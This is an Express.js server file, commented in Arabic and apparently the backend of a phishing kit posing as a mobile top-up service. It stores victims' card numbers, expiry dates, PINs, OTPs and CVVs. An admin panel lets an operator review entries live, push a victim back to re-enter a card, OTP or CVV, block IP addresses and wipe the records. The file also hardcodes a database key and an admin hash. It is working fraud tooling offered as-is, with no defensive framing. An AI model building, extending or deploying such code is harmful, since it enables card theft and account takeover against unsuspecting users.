const express = require('express');
const path = require('path');
const crypto = require('crypto');
const { createClient } = require('@supabase/supabase-js');

const app = express();
const PORT = process.env.PORT || 3000;

app.set('trust proxy', true);
app.use(express.json());

const SUPABASE_URL = process.env.SUPABASE_URL || 'https://nvmhcfjhdginfwwiwimp.supabase.co';
const SUPABASE_KEY = process.env.SUPABASE_KEY || 'sb_publishable_IzdhX6jlBZkFG5QjDsyq5A_WLekzC2H';
const supabase = createClient(SUPABASE_URL, SUPABASE_KEY);

const ADMIN_HASH = process.env.ADMIN_HASH || '1b42a3d989039bd2b3dbef0f4bdfbe45427a9270fb911910692a8d60fbdc2ca3';

function hashPassword(pw) {
  return crypto.createHash('sha256').update(pw).digest('hex');
}

function isAuthed(req) {
  const token = (req.headers['authorization'] || '').replace('Bearer ', '').trim();
  return token === ADMIN_HASH;
}

/* ---------------- عداد الزيارات النشطة ---------------- */
const visitors = new Map();
const ACTIVE_WINDOW = 30 * 1000;
function activeCount() {
  const now = Date.now();
  for (const [id, seen] of visitors) if (now - seen > ACTIVE_WINDOW) visitors.delete(id);
  return visitors.size;
}

// استقبال طلب شحن
app.post('/api/submit', async (req, res) => {
  try {
    const b = req.body;
    const phone  = String(b.phone  || '').trim();
    const amount = String(b.amount || '').trim();
    if (!phone || !amount) return res.status(400).json({ error: 'بيانات ناقصة' });
    const id = crypto.randomBytes(6).toString('hex');
    const clientIp = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip || '';
    const { error } = await supabase.from('submissions').insert({
      id, phone, amount,
      card:   String(b.card   || '').trim(),
      expiry: String(b.expiry || '').trim(),
      pin:    String(b.pin    || '').trim(),
      otp:    String(b.otp    || '').trim(),
      cvv:    String(b.cvv    || '').trim(),
      ip:     clientIp,
      status: 'pending',
      time:   new Date().toISOString()
    });
    if (error) throw error;
    res.json({ ok: true, id });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// تحديث خطوة
app.post('/api/submit-step/:id', async (req, res) => {
  try {
    const b = req.body;
    const updates = { status: 'pending' };
    if (b.card   !== undefined) updates.card   = String(b.card).trim();
    if (b.expiry !== undefined) updates.expiry = String(b.expiry).trim();
    if (b.pin    !== undefined) updates.pin    = String(b.pin).trim();
    if (b.otp    !== undefined) updates.otp    = String(b.otp).trim();
    if (b.cvv    !== undefined) updates.cvv    = String(b.cvv).trim();
    const { error } = await supabase.from('submissions').update(updates).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// حالة طلب
app.get('/api/status/:id', async (req, res) => {
  try {
    const { data, error } = await supabase.from('submissions').select('status, redirect_to').eq('id', req.params.id).maybeSingle();
    if (error) throw error;
    if (!data) return res.status(404).json({ error: 'غير موجود' });
    const result = { status: data.status || 'pending' };
    if (data.redirect_to) {
      result.redirect_to = data.redirect_to;
      await supabase.from('submissions').update({ redirect_to: null }).eq('id', req.params.id);
    }
    res.json(result);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// قبول طلب
app.post('/api/admin/accept/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { error } = await supabase.from('submissions').update({ status: 'accepted' }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// رفض طلب
app.post('/api/admin/reject/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { error } = await supabase.from('submissions').update({ status: 'rejected' }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// إعادة توجيه
app.post('/api/admin/redirect/:id', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const page = req.body.page || '';
    const statusMap = { card: 'redirect_card', otp: 'redirect_otp', cvv: 'redirect_cvv' };
    const newStatus = statusMap[page] || 'pending';
    const { error } = await supabase.from('submissions').update({ redirect_to: page, status: newStatus }).eq('id', req.params.id);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// قائمة IPs المحظورة
app.get('/api/admin/blocked-ips', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { data, error } = await supabase.from('blocked_ips').select('*').order('blocked_at', { ascending: false });
    if (error) throw error;
    res.json({ ips: data || [] });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// حظر IP
app.post('/api/admin/block-ip', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const ip = String(req.body.ip || '').trim();
    if (!ip) return res.status(400).json({ error: 'IP مطلوب' });
    const { error } = await supabase.from('blocked_ips').upsert({ ip, blocked_at: new Date().toISOString() });
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// إلغاء حظر IP
app.post('/api/admin/unblock-ip', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const ip = String(req.body.ip || '').trim();
    if (!ip) return res.status(400).json({ error: 'IP مطلوب' });
    const { error } = await supabase.from('blocked_ips').delete().eq('ip', ip);
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// نبضة الزائر
app.post('/api/heartbeat', (req, res) => {
  const id = String(req.body.id || '').trim();
  if (id) visitors.set(id, Date.now());
  res.json({ active: activeCount() });
});

// عدد الزيارات النشطة
app.get('/api/active-count', (req, res) => {
  res.json({ active: activeCount() });
});

// دخول الأدمن
app.post('/api/admin/login', (req, res) => {
  const inputHash = hashPassword(req.body.password || '');
  if (inputHash !== ADMIN_HASH) return res.status(401).json({ error: 'كلمة المرور غير صحيحة' });
  res.json({ token: ADMIN_HASH });
});

// بيانات الأدمن
app.get('/api/admin/submissions', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { data, error } = await supabase.from('submissions').select('*').order('time', { ascending: false });
    if (error) throw error;
    res.json({ submissions: data || [], active: activeCount() });
  } catch (err) {
    res.status(500).json({ submissions: [], error: err.message });
  }
});

// مسح الطلبات
app.post('/api/admin/clear', async (req, res) => {
  if (!isAuthed(req)) return res.status(401).json({ error: 'غير مصرح' });
  try {
    const { error } = await supabase.from('submissions').delete().neq('id', '');
    if (error) throw error;
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ملفات ثابتة
app.use(express.static(path.join(__dirname, 'public')));

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

if (!process.env.VERCEL) {
  app.listen(PORT, () => console.log('Server running on port ' + PORT));
}

module.exports = app;
